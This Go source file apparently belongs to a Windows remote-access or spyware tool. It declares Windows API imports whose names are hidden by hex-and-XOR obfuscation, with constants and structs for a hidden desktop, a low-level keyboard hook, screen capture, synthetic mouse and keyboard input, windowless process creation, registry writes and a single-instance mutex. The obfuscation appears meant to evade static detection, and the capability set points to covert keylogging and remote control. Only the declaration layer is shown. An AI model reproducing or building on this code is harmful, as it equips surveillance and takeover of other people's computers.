package x

import (
	"encoding/hex"
	"syscall"
)

var (
	user32   = syscall.NewLazyDLL("user32.dll")
	gdi32    = syscall.NewLazyDLL("gdi32.dll")
	kernel32 = syscall.NewLazyDLL("kernel32.dll")
	advapi32 = syscall.NewLazyDLL("advapi32.dll")

	createDesktopW           = user32.NewProc(dq("7445525643527352445c43584760"))
	setThreadDesktop         = user32.NewProc(dq("645243635f455256537352445c435847"))
	closeDesktop             = user32.NewProc(dq("745b5844527352445c435847"))
	getDC                    = user32.NewProc(dq("7052437374"))
	releaseDC                = user32.NewProc(dq("65525b525644527374"))
	getSystemMetrics         = user32.NewProc(dq("705243644e4443525a7a5243455e5444"))
	sendMessageTimeoutW      = user32.NewProc(dq("645259537a524444565052635e5a5258424360"))
	setWindowsHookExW        = user32.NewProc(dq("645243605e59535840447f58585c724f60"))
	unhookWindowsHookEx      = user32.NewProc(dq("62595f58585c605e59535840447f58585c724f"))
	callNextHookEx           = user32.NewProc(dq("74565b5b79524f437f58585c724f"))
	getMessageW              = user32.NewProc(dq("7052437a52444456505260"))
	translateMessage         = user32.NewProc(dq("63455659445b5643527a524444565052"))
	dispatchMessageW         = user32.NewProc(dq("735e44475643545f7a52444456505260"))
	toUnicodeEx              = user32.NewProc(dq("635862595e54585352724f"))
	getTopWindow             = user32.NewProc(dq("705243635847605e59535840"))
	getWindow                = user32.NewProc(dq("705243605e59535840"))
	isWindowVisible          = user32.NewProc(dq("7e44605e59535840615e445e555b52"))
	getWindowRect            = user32.NewProc(dq("705243605e5953584065525443"))
	printWindow              = user32.NewProc(dq("67455e5943605e59535840"))
	getWindowThreadProcessId = user32.NewProc(dq("705243605e59535840635f45525653674558545244447e53"))
	getGUIThreadInfo         = user32.NewProc(dq("70524370627e635f455256537e595158"))
	screenToClient           = user32.NewProc(dq("6454455252596358745b5e525943"))
	postMessageW             = user32.NewProc(dq("675844437a52444456505260"))
	mapVirtualKeyW           = user32.NewProc(dq("7a5647615e454342565b7c524e60"))
	isWindow                 = user32.NewProc(dq("7e44605e59535840"))

	getModuleHandleW  = kernel32.NewProc(dq("7052437a5853425b527f5659535b5260"))
	getKeyboardLayout = user32.NewProc(dq("7052437c524e55585645537b564e584243"))
	createProcessW    = kernel32.NewProc(dq("7445525643526745585452444460"))
	terminateProcess  = kernel32.NewProc(dq("6352455a5e5956435267455854524444"))

	createCompatibleDC     = gdi32.NewProc(dq("74455256435274585a4756435e555b527374"))
	createCompatibleBitmap = gdi32.NewProc(dq("74455256435274585a4756435e555b52755e435a5647"))
	selectObject           = gdi32.NewProc(dq("64525b52544378555d525443"))
	bitBlt                 = gdi32.NewProc(dq("755e43755b43"))
	patBlt                 = gdi32.NewProc(dq("675643755b43"))
	getDIBits              = gdi32.NewProc(dq("705243737e755e4344"))
	deleteObject           = gdi32.NewProc(dq("73525b52435278555d525443"))
	deleteDC               = gdi32.NewProc(dq("73525b5243527374"))

	regCreateKeyExW  = advapi32.NewProc(dq("6552507445525643527c524e724f60"))
	regQueryValueExW = advapi32.NewProc(dq("655250664252454e61565b4252724f60"))
	regSetValueExW   = advapi32.NewProc(dq("65525064524361565b4252724f60"))
	regDeleteValueW  = advapi32.NewProc(dq("65525073525b52435261565b425260"))
	createMutexW     = kernel32.NewProc(dq("7445525643527a4243524f60"))
	setLastError     = kernel32.NewProc(dq("6452437b5644437245455845"))
)

const (
	genericAll           = 0x10000000
	smCXScreen           = 0
	smCYScreen           = 1
	srcCopy              = 0x00cc0020
	blackness            = 0x00000042
	gwHwndLast           = 1
	gwHwndNext           = 2
	gwHwndPrev           = 3
	gwChild              = 5
	pwRenderFullContent  = 2
	dibRGBColors         = 0
	hwndBroadcast        = 0xffff
	wmSettingChange      = 0x001a
	wmMouseMove          = 0x0200
	wmLButtonDown        = 0x0201
	wmLButtonUp          = 0x0202
	wmRButtonDown        = 0x0204
	wmRButtonUp          = 0x0205
	wmMButtonDown        = 0x0207
	wmMButtonUp          = 0x0208
	wmMouseWheel         = 0x020a
	wmXButtonDown        = 0x020b
	wmXButtonUp          = 0x020c
	wmChar               = 0x0102
	mkLButton            = 0x0001
	mkRButton            = 0x0002
	mkShift              = 0x0004
	mkControl            = 0x0008
	mkMButton            = 0x0010
	mkXButton1           = 0x0020
	mkXButton2           = 0x0040
	smtoAbortIfHung      = 0x0002
	createNoWindow       = 0x08000000
	createNewGroup       = 0x00000200
	startupUseStdHandles = 0x00000100
	waitTimeout          = 0x00000102
	whKeyboardLL         = 13
	wmKeyDown            = 0x0100
	wmKeyUp              = 0x0101
	wmSysKeyDown         = 0x0104
	wmSysKeyUp           = 0x0105
)

type point struct {
	X int32
	Y int32
}

type guiThreadInfo struct {
	CbSize        uint32
	Flags         uint32
	HwndActive    uintptr
	HwndFocus     uintptr
	HwndCapture   uintptr
	HwndMenuOwner uintptr
	HwndMoveSize  uintptr
	HwndCaret     uintptr
	RcCaret       winRect
}

type winRect struct {
	Left   int32
	Top    int32
	Right  int32
	Bottom int32
}

type bitmapInfoHeader struct {
	Size          uint32
	Width         int32
	Height        int32
	Planes        uint16
	BitCount      uint16
	Compression   uint32
	SizeImage     uint32
	XPelsPerMeter int32
	YPelsPerMeter int32
	ClrUsed       uint32
	ClrImportant  uint32
}

type startupInfoW struct {
	Cb            uint32
	Reserved      *uint16
	Desktop       *uint16
	Title         *uint16
	X             uint32
	Y             uint32
	XSize         uint32
	YSize         uint32
	XCountChars   uint32
	YCountChars   uint32
	FillAttribute uint32
	Flags         uint32
	ShowWindow    uint16
	CbReserved2   uint16
	Reserved2     *byte
	StdInput      syscall.Handle
	StdOutput     syscall.Handle
	StdErr        syscall.Handle
}

type processInformation struct {
	Process   syscall.Handle
	Thread    syscall.Handle
	ProcessId uint32
	ThreadId  uint32
}

type kbdHookStruct struct {
	VkCode    uint32
	ScanCode  uint32
	Flags     uint32
	Time      uint32
	ExtraInfo uintptr
}

func dq(s string) string {
	b, _ := hex.DecodeString(s)
	for i := range b {
		b[i] ^= 0x37
	}
	return string(b)
}

func wide(s string) *uint16 {
	p, _ := syscall.UTF16PtrFromString(s)
	return p
}
